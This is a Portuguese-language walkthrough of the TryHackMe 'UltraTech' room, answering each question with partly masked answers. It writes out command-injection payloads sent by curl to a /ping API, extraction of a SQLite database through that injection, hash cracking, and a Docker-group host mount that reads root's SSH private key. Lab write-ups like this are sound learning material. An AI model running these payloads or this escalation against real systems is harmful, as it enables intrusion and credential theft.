# UltraTech

- Sala: [TryHackMe — UltraTech](https://tryhackme.com/room/ultratech1)
- Categoria: exploração web e sistemas
- Técnicas: enumeração, injeção de comandos em API, SQLite, hash e grupo Docker.

## Pergunta 1 - Software na porta 8081

Inicie apenas a Lab Machine e use a Kali pela VPN. Rode `nmap -sC -sV -p- <IP>` e examine a identificação de serviço na porta 8081. Confirme o produto no cabeçalho HTTP e no JavaScript servido pela API.

Resposta: `Nod...`

## Pergunta 2 - Outra porta não padrão

No mesmo Nmap completo, separe as portas usuais das portas altas. A outra porta alta que oferece HTTP à aplicação é o número pedido.

Resposta: `313...`

## Pergunta 3 - Software nessa porta

Execute `nmap -sV -p <PORTA_ENCONTRADA> <IP>` e leia o produto do servidor na resposta HTTP desse serviço, sem usar o banner da API da porta 8081.

Resposta: `Apa...`

## Pergunta 4 - Distribuição GNU/Linux

Consulte os cabeçalhos e páginas de erro dos serviços e a detecção de versão do Nmap. A distribuição Linux aparece nessas pistas; valide-a novamente depois do acesso SSH com `cat /etc/os-release`.

Resposta: `Ubu...`

## Pergunta 5 - Número de rotas da API usadas pela aplicação web

Abra o JavaScript carregado pelo front-end no serviço HTTP da outra porta, por exemplo com `curl -s "http://<IP>:<PORTA_WEB>/js/api.js"`. Procure a função que monta o URL da API e as chamadas `XMLHttpRequest`/`form.action`. Conte os **caminhos de API distintos** que a interface usa; não conte arquivos estáticos nem chamadas repetidas à mesma rota.

Resposta: `...`

## Pergunta 6 - Arquivo do banco de dados

No JavaScript, identifique a rota `/ping` e o parâmetro `ip`. Teste primeiro um endereço simples e depois uma substituição curta de comando. Mantenha as crases **dentro de aspas simples** na Kali para que sejam enviadas ao servidor, em vez de serem executadas localmente:

```bash
curl -sG --data-urlencode 'ip=127.0.0.1' 'http://<IP>:8081/ping'
curl -sG --data-urlencode 'ip=`id`' 'http://<IP>:8081/ping'
curl -sG --data-urlencode 'ip=`ls`' 'http://<IP>:8081/ping'
```

O resultado de `id` confirma a execução no laboratório; o de `ls` revela o nome do banco SQLite na pasta da API.

Resposta: `ute...`

## Pergunta 7 - Hash da senha do primeiro usuário

Use a mesma injeção para codificar o banco em Base64 sem que os bytes binários sejam corrompidos pela resposta HTTP:

```bash
curl -sG --data-urlencode 'ip=`base64 -w0 <ARQUIVO_SQLITE>`' 'http://<IP>:8081/ping'
```

Copie a cadeia Base64 do resultado de `ping`, decodifique-a em um arquivo local com `base64 -d` e confirme `file banco.sqlite`. Abra a cópia com `sqlite3 banco.sqlite '.tables'`, consulte a tabela de usuários e copie somente o hash do primeiro registro.

Resposta: `f35...`

## Pergunta 8 - Senha desse hash

Identifique o formato do hash extraído e teste-o com `john` ou `hashcat` usando uma wordlist do laboratório. Confira a correspondência com `john --show` ou `hashcat --show`, preservando a senha fora do guia. Use-a para entrar por SSH na conta correspondente.

Resposta: `n10...`

## Pergunta 9 - Nove primeiros caracteres da chave SSH privada de root

Na shell, confirme com `id` que o usuário pertence ao grupo `docker` e liste as imagens locais com `docker images`. Monte `/` do host em um contêiner temporário, somente para leitura, e mostre apenas os nove primeiros caracteres da chave:

```sh
docker run --rm -v /:/mnt:ro <IMAGEM_LOCAL> sh -c "grep -v '^-----' /mnt/root/.ssh/id_rsa | tr -d '\n' | head -c 9"
```

Não copie a chave completa para o guia ou para outros sistemas. Encerre a Lab Machine após conferir as respostas.

Resposta: `MII...`

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
